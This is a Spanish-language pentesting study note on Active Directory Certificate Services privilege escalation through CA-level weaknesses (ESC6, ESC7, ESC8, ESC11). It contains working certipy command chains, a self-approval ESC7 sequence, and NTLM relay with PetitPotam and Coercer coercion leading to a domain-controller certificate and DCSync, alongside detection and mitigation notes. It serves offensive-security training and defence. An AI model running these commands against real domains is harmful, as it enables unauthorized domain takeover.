---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "ESC que atacan la CA, no la plantilla: SAN arbitrario CA-wide (ESC6), ACL de la CA (ESC7) y relay NTLM a la inscripción web (ESC8) o RPC (ESC11)"
Fecha de actualización: 2026-12-26
Nota previa: "[[41 - Escalada por plantillas (ESC1-ESC4)]]"
Nota siguiente: "[[43 - Mapeo débil y ESCs modernos (ESC9-ESC17)]]"
Area: "[[AD ADCS.base|ADCS]]"
---

Cuando ninguna plantilla es vulnerable, el fallo puede estar en la **propia CA**: su configuración global, su ACL o sus interfaces de red. Estos ESC no dependen de una plantilla concreta.

# ESC6 — SAN arbitrario a nivel de CA

Si la CA tiene activada la flag <mark style="background: #FFB86CA6;">`EDITF_ATTRIBUTESUBJECTALTNAME2`</mark>, **cualquier** solicitud puede especificar un SAN arbitrario — como ESC1, pero sobre **cualquier** plantilla de autenticación, aunque no permita elegir el sujeto. Lo detecta `certipy find` (campo `User Specified SAN: Enabled`). El abuso es un `req` con `-upn administrator` contra cualquier plantilla de cliente:

```shell-session
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'User' -upn administrator@inlanefreight.local -sid 'S-1-5-21-...-500'
```

> [!info]+ ESC6 y el parche de mayo de 2022
> El endurecimiento de `CVE-2022-26923` hizo que, en CAs parcheadas, el SAN del atributo **no** se use si el certificado lleva la extensión de SID fuerte. En la práctica ESC6 sigue vivo donde la flag está puesta y el entorno no aplica strong mapping, o combinado con ESC9/ESC16. Compruébalo, no lo descartes por viejo.

# ESC7 — ACL abusable sobre la CA

La CA tiene dos permisos sensibles, y <mark style="background: #ADCCFFA6;">la relación entre ellos es lo que hace el ataque</mark>:

| Permiso | Qué concede |
| --- | --- |
| **ManageCA** | Control amplio sobre la configuración de la CA, **incluido añadirte a ti mismo al rol de *officer*** y habilitar plantillas deshabilitadas |
| **ManageCertificates** (*officer*) | Aprobar o denegar solicitudes pendientes y revocar certificados emitidos |

<mark style="background: #FF5582A6;">`ManageCA` solo ya basta, porque te permite concederte el otro</mark>. Esa es la cadena completa: te nombras officer, habilitas una plantilla que no deberías poder usar, pides un certificado que la CA **deniega** por falta de derechos de inscripción, y acto seguido lo apruebas tú con el rol que acabas de darte.

La plantilla elegida suele ser `SubCA`, integrada y normalmente inscribible solo por administradores — justo por eso sirve: su denegación es predecible y su EKU vale para todo.

```shell-session
# 1. ManageCA: nómbrate officer (te concedes ManageCertificates)
$ certipy ca -u raj@inlanefreight.local -p 'pass' -ca 'INLANEFREIGHT-CA' -add-officer raj
# 2. ManageCA: habilita la plantilla SubCA en la CA
$ certipy ca -u raj@inlanefreight.local -p 'pass' -ca 'INLANEFREIGHT-CA' -enable-template 'SubCA'
# 3. Pide el certificado: será DENEGADO, pero guarda el ID y la clave privada
$ certipy req -u raj@inlanefreight.local -p 'pass' -ca 'INLANEFREIGHT-CA' -template 'SubCA' \
      -upn administrator@inlanefreight.local -sid 'S-1-5-21-...-500'
# 4. Officer: aprueba tu propia solicitud denegada
$ certipy ca -u raj@inlanefreight.local -p 'pass' -ca 'INLANEFREIGHT-CA' -issue-request <ID>
# 5. Recupera el certificado ya emitido
$ certipy req -u raj@inlanefreight.local -p 'pass' -ca 'INLANEFREIGHT-CA' -retrieve <ID>
```

> [!important]+ El paso 3 "falla" y eso es lo correcto
> <mark style="background: #8000E1A6;">La solicitud se **deniega**, no se queda pendiente</mark> — y mucha gente aborta el ataque ahí pensando que no funciona. Certipy guarda localmente el ID y la **clave privada** de esa solicitud denegada; el paso 5 solo recupera el certificado y lo empareja con la clave que ya tenías. Por eso no puedes saltarte el paso 3 ni hacerlo desde otra máquina.
>
> Un apunte de precisión: está documentado que `-add-officer` y `-enable-template` usan **ManageCA**. Que `-issue-request` dependa de `ManageCertificates` es lo coherente con el ataque y con la descripción del permiso, pero <mark style="background: #FFB8EBA6;">no he encontrado la frase que lo diga de forma literal</mark>: trátalo como inferencia razonable, no como dato citado.

> [!danger]+ ESC7 deja la CA tocada
> Los pasos 1 y 2 **modifican la configuración de la CA de producción**: un officer de más y una plantilla habilitada que estaba deshabilitada a propósito. Hay que revertir ambos (`-remove-officer`, y deshabilitar la plantilla) o dejas la escalada abierta a cualquiera. Y a diferencia de ESC4, aquí no hay un fichero de backup que restaure: anota el estado previo antes de tocar.
# ESC8 — relay NTLM a la inscripción web

<mark style="background: #ADCCFFA6;">La interfaz de inscripción web de la CA (`http://<ca>/certsrv/`) acepta autenticación NTLM, y por defecto **no exige** protección de canal</mark>. Eso la hace relayable: coaccionas a una máquina de alto valor (el DC) para que se autentique contra ti, **relayas** esa autenticación a la web de la CA y obtienes un **certificado del DC** — que canjeas por un TGT y usas para DCSync. Es el patrón **coacción → relay → ADCS** de [[49 - Vulnerabilidades bleeding-edge]], aquí con todo el detalle del lado ADCS:

```mermaid
flowchart LR
    A[Atacante: certipy relay] -->|escucha| A
    A -->|Coerción: PetitPotam contra el DC| DC
    DC -->|Auth NTLM| A
    A -->|Relay a http://ca/certsrv| CA
    CA -->|Certificado de DC01$| A
    A -->|certipy auth -> TGT -> DCSync| DOM[Dominio]
```

```shell-session
# Terminal 1: relay a la CA pidiendo un cert de plantilla DomainController
$ certipy relay -target 'http://ca01.inlanefreight.local' -template DomainController
# Terminal 2: coacciona al DC a autenticarse contra el atacante
$ python3 PetitPotam.py <attacker-ip> 172.16.5.5
# Con el .pfx de DC01$ -> TGT -> DCSync
$ certipy auth -pfx dc01.pfx -dc-ip 172.16.5.5
```

<mark style="background: #8000E1A6;">ESC8 es, junto a la RBCD, el destino más rentable de la coerción en 2026</mark>: no necesita ninguna plantilla vulnerable, solo la web de la CA sin EPA (Extended Protection for Authentication).


## La coerción: no te quedes en PetitPotam

El relay necesita que alguien se autentique contra ti, y <mark style="background: #FFB86CA6;">ahí es donde fracasan la mayoría de los intentos en 2026</mark>: el material viejo enseña solo PetitPotam, que es el método más parcheado de todos. `Coercer` automatiza doce y nombra estos cinco explícitamente:

| Método | Protocolo | Nota |
| --- | --- | --- |
| **PrinterBug** | `MS-RPRN` | El clásico; depende del servicio Print Spooler |
| **PetitPotam** | `MS-EFSR` | El más conocido y el más mitigado |
| **ShadowCoerce** | `MS-FSRVP` | Requiere el rol de VSS para shares |
| **DFSCoerce** | `MS-DFSNM` | <mark style="background: #FF5582A6;">El que más sobrevive: DFS no se desactiva</mark> |
| **CheeseOunce** | `MS-EVEN` | Registro de eventos remoto |

```shell-session
$ Coercer.py coerce -u raj -p 'pass' -d inlanefreight.local \
      --target 172.16.5.5 --listener-ip 10.10.14.5
$ Coercer.py scan -u raj -p 'pass' -d inlanefreight.local --target 172.16.5.5
```

El subcomando `scan` es el que conviene lanzar primero: te dice **qué interfaces responden** en el objetivo antes de intentar coaccionar a ciegas, lo que evita una ráfaga de llamadas RPC fallidas contra un DC — que es una firma clarísima.

> [!warning]+ Lo que no está documentado
> El README de `Coercer` **no publica** el estado de parcheo de cada método, ni cuál prefiere, ni los requisitos de servicio. <mark style="background: #FFB8EBA6;">Las notas de la tabla sobre qué sigue funcionando son conocimiento operativo de la comunidad, no cita de la herramienta</mark>: compruébalo en el objetivo con `scan` en vez de asumirlo. Lo que sí dice el README es que son «12 methods» y solo nombra cinco, así que ni siquiera la lista de arriba está completa.

# ESC11 — relay NTLM a la interfaz RPC

Variante de ESC8 contra la interfaz **RPC** de inscripción (`MS-ICPR`, `ICertPassage`): si la CA no exige `IF_ENFORCEENCRYPTICERTREQUEST`, su RPC también acepta NTLM relayado. Útil cuando la inscripción **web** no está, pero la CA sí:

```shell-session
$ certipy relay -target 'rpc://ca01.inlanefreight.local' -ca 'INLANEFREIGHT-CA' -template DomainController
```

> [!warning]+ Detección
> ESC8/ESC11 generan una **autenticación de máquina inesperada** (coerción) y la **emisión de un certificado** en la CA (`4886`/`4887`) a nombre del DC — altísima fidelidad. ESC7 deja cambios de configuración de la CA. Las mitigaciones para el informe: EPA + HTTPS en la web de la CA, firmar las solicitudes RPC, quitar `EDITF_ATTRIBUTESUBJECTALTNAME2`, auditar las ACL de la CA. Detección y OPSEC en [[44 - Persistencia por ADCS y detección]].
>
> Fuentes: [SpecterOps — Certified Pre-Owned](https://specterops.io/blog/2021/06/17/certified-pre-owned/), [Certipy wiki](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation), [Coercer](https://github.com/p0dalirius/Coercer), [ESC11 — Compass Security](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/). Coerción en [[49 - Vulnerabilidades bleeding-edge]].
